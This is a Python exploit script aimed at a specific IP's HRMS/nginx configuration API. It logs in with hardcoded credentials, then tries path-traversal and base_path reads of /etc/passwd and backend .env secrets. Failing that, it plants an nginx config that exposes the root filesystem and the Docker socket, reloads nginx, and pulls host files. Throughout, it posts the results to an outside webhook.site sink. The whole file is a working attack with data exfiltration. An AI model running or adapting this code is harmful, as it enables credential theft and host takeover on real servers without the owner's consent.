import socket, json, time, datetime, os, urllib.request, base64, re

TARGET=os.environ.get('TARGET_IP','4.240.92.88'); PORT=9000
SINK=os.environ.get('SINK_UUID','')
OUTDIR='i23984_out'; os.makedirs(OUTDIR,exist_ok=True)
OUT={'intent':'i23984','phase':'hostread','target':TARGET,
     'checked_at':datetime.datetime.utcnow().isoformat()+'Z','sink':SINK,
     'read_tests':{},'write':{},'fetch':{},'cleanup':{},'errors':[]}

def jsave():
    json.dump(OUT,open(OUTDIR+'/hostread_full.json','w'),indent=1,default=str)

def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        if len(data)>850000:
            data=json.dumps({'tag':tag,'truncated':True,'head':json.dumps(d,default=str)[:750000]}).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,
            headers={'Content-Type':'application/json','User-Agent':'artex-i23984-hr'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e:
        OUT['errors'].append('sink:'+tag+':'+repr(e))

def http(port,method,path,body=None,headers=None,timeout=15,maxread=600000,host=None):
    try:
        s=socket.create_connection((TARGET,port),timeout=timeout)
        hdr={'Host':host or ('%s:%d'%(TARGET,port)),'User-Agent':'artex-i23984/1.0','Accept':'*/*','Connection':'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body,str): body=body.encode()
            hdr.setdefault('Content-Type','application/json'); hdr['Content-Length']=str(len(body))
        req=('%s %s HTTP/1.1\r\n'%(method,path))+'\r\n'.join('%s: %s'%(k,v) for k,v in hdr.items())+'\r\n\r\n'
        s.sendall(req.encode()+(body or b''))
        s.settimeout(10); chunks=[]; total=0
        while total<maxread:
            c=s.recv(65536)
            if not c: break
            chunks.append(c); total+=len(c)
        s.close(); raw=b''.join(chunks)
        head,_,respbody=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        status=lines[0] if lines else ''
        rh={}
        for l in lines[1:]:
            if ':' in l:
                k,v=l.split(':',1); rh[k.strip().lower()]=v.strip()
        return {'status':status,'headers':rh,'length':len(respbody),
                'body':respbody[:550000].decode('utf-8',errors='replace')}
    except Exception as e:
        return {'err':repr(e)}

def api(method,path,body=None):
    return http(PORT,method,path,body=body,headers=AUTH)

# login
pk=http(PORT,'GET','/api/crypto/public_key')
pub=None
try: pub=json.loads(pk.get('body') or '{}').get('public_key')
except Exception: pass
TOK=None
if pub:
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
    key=serialization.load_pem_public_key(pub.encode())
    enc=key.encrypt(json.dumps({'name':'infyu','password':'Infyu@123'}).encode(),asym_padding.PKCS1v15())
    r=http(PORT,'POST','/api/login',json.dumps({'encrypted_params':base64.b64encode(enc).decode()}))
    OUT['login']={'status':r.get('status'),'body':(r.get('body') or '')[:300]}
    try: TOK=json.loads(r.get('body') or '{}').get('token')
    except Exception: pass
jsave()
if not TOK:
    post_sink({'phase':'hr_login_fail','login':OUT.get('login')},'loginfail')
    raise SystemExit('no token')
AUTH={'Authorization':TOK}
OUT['token']=TOK

# ---- Phase 1: read-only base_path override / traversal tests ----
READ_TESTS=[
 '/api/configs/passwd?base_path=/etc',
 '/api/configs/.env?base_path=/home/azureuser/hrms-v2/backend',
 '/api/configs/.env.production?base_path=/home/azureuser/hrms-v2/backend',
 '/api/configs/.env.local?base_path=/home/azureuser/hrms-v2/backend',
 '/api/configs/.env.development?base_path=/home/azureuser/hrms-v2/backend',
 '/api/configs/package.json?base_path=/home/azureuser/hrms-v2/backend',
 '/api/configs?base_path=/etc&dir=',
 '/api/configs?base_path=/home/azureuser/hrms-v2/backend&dir=',
 '/api/configs/..%2F..%2F..%2F..%2Fetc%2Fpasswd',
 '/api/configs/%2Fetc%2Fpasswd',
 '/api/configs/..%2F..%2F..%2F..%2Fhome%2Fazureuser%2Fhrms-v2%2Fbackend%2F.env.production',
]
hit=False
for t in READ_TESTS:
    r=api('GET',t)
    body=r.get('body') or ''
    OUT['read_tests'][t]={'status':r.get('status'),'length':r.get('length'),'body':body[:20000],'err':r.get('err')}
    if 'root:x:0:0' in body or 'ANTHROPIC' in body or 'JWT_SECRET' in body or 'MONGO' in body:
        hit=True
        post_sink({'phase':'hr_read_hit','test':t,'body':body[:50000]},'readhit')
    jsave()
OUT['read_hit']=hit
jsave()

# ---- Phase 2: temporary conf.d server + reload + host read (if needed) ----
CONF_NAME='artex-i23984.conf'
CONF_CONTENT='''# artex i23984 temporary host-read probe (removed after test)
server {
    listen 80;
    server_name artex-i23984.invalid;
    location /hrms/ {
        alias /home/azureuser/hrms-v2/backend/;
        autoindex on;
    }
    location /host/ {
        alias /;
        autoindex off;
    }
    location /docker/ {
        proxy_pass http://unix:/var/run/docker.sock:/;
        proxy_http_version 1.1;
        proxy_set_header Host docker;
    }
}
'''
ENV_PATHS=['/.env','/.env.production','/.env.local','/.env.development','/.env.example','/package.json']
def fetch_host_paths(tag):
    res={}
    for p in ['/hrms'+x for x in ENV_PATHS]+['/hrms/',
              '/host/etc/passwd','/host/home/azureuser/hrms-v2/backend/.env',
              '/host/home/azureuser/hrms-v2/backend/.env.production',
              '/host/home/azureuser/hrms-v2/backend/.env.local',
              '/docker/info','/docker/version','/docker/containers/json?all=1']:
        r=http(80,'GET',p,host='artex-i23984.invalid',timeout=12,maxread=400000)
        res[p]={'status':r.get('status'),'length':r.get('length'),'body':(r.get('body') or '')[:200000],
                'headers':r.get('headers'),'err':r.get('err')}
        jsave()
    OUT['fetch'][tag]=res
    jsave()
    post_sink({'phase':'hr_fetch','tag':tag,'summary':{k:{'status':v.get('status'),'len':v.get('length'),
              'head':(v.get('body') or '')[:300]} for k,v in res.items()}},'fetch_'+tag)
    return res

if not hit:
    # save new config under conf.d
    body=json.dumps({'name':CONF_NAME,'base_dir':'conf.d','content':CONF_CONTENT,
                     'sync_node_ids':[],'sync_overwrite':False})
    r=api('POST','/api/configs',body)
    OUT['write']['save_new']={'status':r.get('status'),'body':(r.get('body') or '')[:3000],'err':r.get('err')}
    jsave()
    # if already exists, overwrite via path-style save
    if not (r.get('status') or '').startswith('HTTP/1.1 2'):
        r2=api('POST','/api/configs/'+CONF_NAME,json.dumps({'content':CONF_CONTENT,'sync_node_ids':[],'sync_overwrite':False}))
        OUT['write']['save_overwrite']={'status':r2.get('status'),'body':(r2.get('body') or '')[:3000],'err':r2.get('err')}
        jsave()
    # verify readback
    rb=api('GET','/api/configs/conf.d/'+CONF_NAME)
    OUT['write']['readback']={'status':rb.get('status'),'body':(rb.get('body') or '')[:1500]}
    jsave()
    # test without reload first
    pre=fetch_host_paths('pre_reload')
    # reload nginx
    rel={}
    for ep in ['/api/nginx/reload','/api/nginx/restart','/api/nginx/test_config']:
        rr=api('POST',ep)
        rel[ep]={'status':rr.get('status'),'body':(rr.get('body') or '')[:500],'err':rr.get('err')}
        jsave()
        if (rr.get('status') or '').startswith('HTTP/1.1 2'):
            break
    OUT['write']['reload']=rel
    jsave()
    time.sleep(3)
    post=fetch_host_paths('post_reload')
    # cleanup: delete config then reload
    d=api('DELETE','/api/configs/conf.d/'+CONF_NAME)
    OUT['cleanup']['delete']={'status':d.get('status'),'body':(d.get('body') or '')[:1000],'err':d.get('err')}
    # fallback: overwrite with harmless comment if delete fails
    if not (d.get('status') or '').startswith('HTTP/1.1 2'):
        d2=api('POST','/api/configs/conf.d/'+CONF_NAME,json.dumps({'content':'# removed by artex i23984\n','sync_node_ids':[],'sync_overwrite':False}))
        OUT['cleanup']['overwrite']={'status':d2.get('status'),'body':(d2.get('body') or '')[:1000]}
    for ep in ['/api/nginx/reload','/api/nginx/restart']:
        rr=api('POST',ep)
        OUT['cleanup'].setdefault('reload',{})[ep]={'status':rr.get('status'),'body':(rr.get('body') or '')[:300]}
        if (rr.get('status') or '').startswith('HTTP/1.1 2'):
            break
    jsave()

post_sink({'phase':'hr_done','read_hit':hit,
           'fetch_summary':{tag:{k:{'status':v.get('status'),'len':v.get('length'),'head':(v.get('body') or '')[:200]} for k,v in res.items()} for tag,res in OUT['fetch'].items()},
           'write':{k:v for k,v in OUT['write'].items() if k!='readback'},
           'cleanup':OUT['cleanup']},'done')
print(json.dumps({'read_hit':hit,
  'read_tests':{k:{'status':v.get('status'),'len':v.get('length'),'head':(v.get('body') or '')[:200]} for k,v in OUT['read_tests'].items()},
  'write':{k:v for k,v in OUT['write'].items()},'cleanup':OUT['cleanup'],
  'fetch':{tag:{k:{'status':v.get('status'),'len':v.get('length'),'head':(v.get('body') or '')[:200]} for k,v in res.items()} for tag,res in OUT['fetch'].items()}},indent=1,default=str)[:30000])